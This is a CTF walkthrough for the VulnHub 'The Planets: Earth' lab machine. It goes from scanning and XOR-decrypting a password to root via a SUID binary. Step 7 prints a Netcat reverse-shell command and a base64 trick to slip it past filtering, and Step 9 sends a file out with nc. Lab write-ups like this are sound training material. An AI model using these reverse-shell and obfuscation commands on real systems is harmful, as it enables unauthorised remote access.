# The Planets: Earth – VulnHub CTF Walkthrough

- **Level**: Easy  
- **Platform**: VulnHub  
- **Author**: Sirkan  
- **Reference**: https://www.vulnhub.com/entry/the-planets-earth,755/  
- **Flags**: 2 (user and root)  
- **IP Address**: Dynamically assigned at boot  

---

## Step 1 – Interacting with the VM

When the virtual machine boots, it displays a login screen:

![Login screen](./../../screenshots/Earth/EarthInit.png)

Default credentials like `admin:admin` or `root:toor` do not work, indicating that the VM is designed to be accessed remotely. I moved to my Kali Linux VM.

To discover the VM's IP address, I toggled its network interface and scanned for local devices from Kali using:

    arp-scan --localnet


![ARP scan](./../../screenshots/Earth/IP-detect.png)

**Note:** Both VMs must be on the same network interface. In this case, NAT mode was used.

---

## Step 2 – Port Scanning

I scanned the open TCP ports using:

    nmap -sC -sV <target_IP>


![Nmap scan](./../../screenshots/Earth/nmap_scan.png)

Three ports were open:

- 22/tcp (SSH)  
- 80/tcp (HTTP)  
- 443/tcp (HTTPS)

SSH access was disabled for anonymous users, and I had no credentials to attempt login.  
Accessing the HTTP and HTTPS ports returned a "Bad Request" response.

![Bad request](./../../screenshots/Earth/bad-req.png)

A `dirb` scan on both services revealed only a `/cgi-bin/` directory, which led nowhere.

![Dirb scan](./../../screenshots/Earth/dirb_dead_end.png)

---

## Step 3 – Analyzing HTTPS

Accessing the HTTPS service triggered a certificate warning:

![Certificate warning](./../../screenshots/Earth/Warning.png)

Inspecting the SSL certificate showed two domain names:

- earth.local  
- terratest.earth.local

![Certificate details](./../../screenshots/Earth/Certificate.png)

I added both names to `/etc/hosts`, pointing to the VM's IP:

    <target_IP> earth.local terratest.earth.local


Now, visiting `https://earth.local` loaded a proper website:

![Website loaded](./../../screenshots/Earth/terratest.png)

At the bottom of the page were encrypted messages worth investigating.

![Encrypted messages](./../../screenshots/Earth/cryptic_messages.png)

---

## Step 4 – Web Enumeration

A new `dirb` scan against `http://terratest.earth.local` revealed an `/admin/` panel:

![Admin panel](./../../screenshots/Earth/dirb_terratest.png)
![Admin login](./../../screenshots/Earth/admin_login.png)

Scanning the HTTPS version uncovered a `robots.txt` file:

![Robots.txt](./../../screenshots/Earth/dirb_terratest_https.png)

The file referenced a hidden resource: `testingnotes.txt`.

---

## Step 5 – Retrieving Credentials

Accessing:

https://terratest.earth.local/testingnotes.txt


...revealed useful information:

- The username for the admin panel: `terra`
- The message on the homepage was XOR-encrypted
- The key was available in `testdata.txt`

![Testing notes](./../../screenshots/Earth/testingnotes.png)

Retrieving the key:

https://terratest.earth.local/testdata.txt


![Test data](./../../screenshots/Earth/testingdata.png)

Using CyberChef, I XOR-decrypted the homepage content with this key.

![Decryption](./../../screenshots/Earth/decryptpassword.png)

One of the decrypted messages repeatedly contained:

**earthclimatechangebad4humans**


Using that as the password for user `terra` successfully authenticated me into the web-based terminal.

![Web terminal](./../../screenshots/Earth/onlineterminal.png)

---

## Step 6 – User Flag

Exploring the system through the online terminal, I found the user flag located at:

    /var/earth_web/user_flag.txt


![Flag 1](./../../screenshots/Earth/cat_flag1.png)

---

## Step 7 – Establishing a Remote Shell

In order to proceed with privilege escalation, I wanted full shell access.

Outbound connections were blocked:

![Connection blocked](./../../screenshots/Earth/remote_connection_forbidden.png)

Attempts to download a payload using `curl` were also blocked:

![Curl blocked](./../../screenshots/Earth/attempt_download_payload.png)

Likewise, a direct Netcat reverse shell failed:

    echo "nc -e /bin/bash <IP> <port>" | bash


![Netcat blocked](./../../screenshots/Earth/unencrypted_nc_bash.png)

To bypass potential static analysis, I encoded the payload in base64:

    echo "nc -e /bin/bash <IP> <port>" | base64

Then sent it like this:

    echo "<encoded_string>" | base64 -d | bash

This successfully triggered the listener on my machine:

    nc -nvlp <port>


![Listener triggered](./../../screenshots/Earth/gotcha_connected.png)

---

## Step 8 – Privilege Escalation

With shell access established, I looked for SUID binaries:

    find / -perm -u=s -type f 2>/dev/null


One file stood out: `/usr/local/bin/reset_root`

![SUID binary](./../../screenshots/Earth/can_exe_with_sudo_privs.png)

Executing it produced an incomplete message:

![Binary output](./../../screenshots/Earth/execute_reset_root.png)

Analyzing it with `file`:

    file reset_root

...revealed that the binary was dynamically linked, not stripped, and setuid-enabled.

![File analysis](./../../screenshots/Earth/file_reset_root.png)

---

## Step 9 – Binary Analysis

Since `ltrace` was not available on the target, I transferred the binary to my Kali machine.

On Kali (listener):

    nc -nvlp <port> > reset_root

On the target:

    nc <kali_ip> <port> < reset_root


![Transfer complete](./../../screenshots/Earth/export_reset_root.png)

Once copied, I ran:

    chmod +x reset_root  
    ltrace ./reset_root



The output indicated that three required files were missing. I created placeholders for them and ran the binary again.

This reset the root password to:

Earth


![Root password reset](./../../screenshots/Earth/success_reset_root.png)

---

## Step 10 – Retrieving the Root Flag

I logged in as:

- Username: `root`
- Password: `Earth`

The root flag was located and readable in the home directory.

![Root access](./../../screenshots/Earth/access_root_Earth.png)

---

## Conclusion

This CTF required:

- SSL certificate inspection to discover hidden virtual hosts
- XOR decryption of page content using exposed keys
- Egress filtering bypass using command obfuscation
- Privilege escalation through a custom setuid binary

An enjoyable and educational challenge, especially for practicing web enumeration and local privilege escalation techniques.